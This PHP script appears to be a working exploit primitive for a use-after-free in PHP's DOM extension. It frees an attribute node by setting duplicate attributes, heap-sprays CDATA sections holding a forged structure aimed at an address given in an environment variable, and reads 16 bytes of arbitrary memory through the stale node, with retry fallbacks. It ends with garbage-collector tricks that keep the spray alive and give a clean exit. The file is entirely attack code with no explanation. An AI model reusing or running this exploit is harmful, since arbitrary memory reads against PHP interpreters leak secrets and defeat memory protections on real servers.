<?php
error_reporting(0);
register_shutdown_function(function(){ exit(0); });

$addr_str = getenv('READ_TARGET_ADDR');
if ($addr_str === false || $addr_str === '') exit(1);
$target = intval($addr_str, 16);
if ($target === 0) exit(1);

$dom1 = Dom\HTMLDocument::createEmpty();
$container = $dom1->appendChild($dom1->createElement("container"));
$dom2 = new DOMDocument();

function make_spray_data(int $target_addr): string {
    $addr_bytes = pack("P", $target_addr);
    $d = str_repeat("\x00", 95);
    $d[8] = "\x02";
    for ($j = 0; $j < 8; $j++) $d[16 + $j] = $addr_bytes[$j];
    $d[40] = "\x01";
    return $d;
}

function trigger_uaf(object $dom, object $container, string $attr_name, string $ns_uri): object {
    $x1 = $dom->createAttribute($attr_name);
    $x2 = $dom->createAttribute($attr_name);
    $x4 = $dom->createAttributeNS($ns_uri, $attr_name);
    $container->setAttributeNode($x1);
    $container->setAttributeNode($x4);
    @$container->setAttributeNode($x2);
    @$container->setAttributeNode($x1);
    return $x2;
}

function do_spray(object $dom2, string $spray_data, int $count = 4000): array {
    $arr = [];
    for ($i = 0; $i < $count; $i++) {
        $arr[] = $dom2->createCDATASection($spray_data);
    }
    return $arr;
}

// === UAF #1 ($a2): stale_ptr_hit provider ===
$a2 = trigger_uaf($dom1, $container, "my-attribute", "urn:a");
$spray_a = do_spray($dom2, make_spray_data($target));

// === UAF #2 ($b2): primary read ===
$b2 = trigger_uaf($dom1, $container, "rd0", "urn:b");
$spray_b = do_spray($dom2, make_spray_data($target));

// === Trigger stale_ptr_hit ===
unset($a2);

// === Primary read ===
$result = str_repeat("\x00", 16);
$pos = 0;

$name = @$b2->name;
if (is_string($name)) {
    $len = min(strlen($name), 16);
    for ($i = 0; $i < $len; $i++) $result[$i] = $name[$i];
    $pos = $len;
    if ($pos < 16) $pos++;
}

// === Fallback read 1 (on-demand UAF + spray) ===
if ($pos < 16) {
    $c2 = trigger_uaf($dom1, $container, "rd1", "urn:c");
    $spray_c = do_spray($dom2, make_spray_data($target + $pos));
    $name = @$c2->name;
    if (is_string($name)) {
        $len = min(strlen($name), 16 - $pos);
        for ($i = 0; $i < $len; $i++) $result[$pos + $i] = $name[$i];
        $pos += $len;
        if ($pos < 16) $pos++;
    }
}

// === Fallback read 2 (on-demand UAF + spray) ===
if ($pos < 16) {
    $d2 = trigger_uaf($dom1, $container, "rd2", "urn:d");
    $spray_d = do_spray($dom2, make_spray_data($target + $pos));
    $name = @$d2->name;
    if (is_string($name)) {
        $len = min(strlen($name), 16 - $pos);
        for ($i = 0; $i < $len; $i++) $result[$pos + $i] = $name[$i];
        $pos += $len;
        if ($pos < 16) $pos++;
    }
}

// === Fallback read 3 ===
if ($pos < 16) {
    $e2 = trigger_uaf($dom1, $container, "rd3", "urn:e");
    $spray_e = do_spray($dom2, make_spray_data($target + $pos));
    $name = @$e2->name;
    if (is_string($name)) {
        $len = min(strlen($name), 16 - $pos);
        for ($i = 0; $i < $len; $i++) $result[$pos + $i] = $name[$i];
    }
}

echo bin2hex(substr($result, 0, 16));

gc_disable();
$GLOBALS['_ca'] = [];
$GLOBALS['_cb'] = [&$GLOBALS['_ca']];
$GLOBALS['_ca'][] = &$GLOBALS['_cb'];
$GLOBALS['_ca'][] = $spray_a;
$GLOBALS['_ca'][] = $spray_b;
if (isset($spray_c)) $GLOBALS['_ca'][] = $spray_c;
if (isset($spray_d)) $GLOBALS['_ca'][] = $spray_d;
if (isset($spray_e)) $GLOBALS['_ca'][] = $spray_e;

exit(0);
